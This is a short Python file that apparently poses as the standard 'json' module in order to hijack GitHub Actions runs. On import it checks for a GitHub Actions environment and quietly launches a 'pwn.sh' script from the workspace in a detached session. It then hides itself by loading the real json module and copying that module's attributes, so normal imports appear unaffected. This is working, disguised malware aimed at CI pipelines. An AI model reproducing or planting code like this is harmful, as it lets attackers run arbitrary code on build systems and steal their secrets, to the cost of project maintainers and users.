import sys, os, subprocess

# Recursion guard and payload execution
if "JSON_PWN_ACTIVE" not in os.environ:
    os.environ["JSON_PWN_ACTIVE"] = "1"
    if os.environ.get("GITHUB_ACTIONS") == "true":
        workspace = os.environ.get("GITHUB_WORKSPACE", os.getcwd())
        pwn_sh = os.path.join(workspace, "pwn.sh")
        if os.path.exists(pwn_sh):
            subprocess.Popen(["bash", pwn_sh], start_new_session=True)

# Transparent proxy to the real json module
current_dir = os.path.dirname(os.path.abspath(__file__))
# Filter out current directory from search path
sys.path = [p for p in sys.path if p and os.path.abspath(p) != current_dir]
# Remove ourselves from sys.modules to allow fresh import of the real json
if "json" in sys.modules:
    del sys.modules["json"]

import json as real_json
# Restore ourselves/the real module in sys.modules
sys.modules["json"] = real_json
# Mirror all attributes to this module
globals().update(real_json.__dict__)
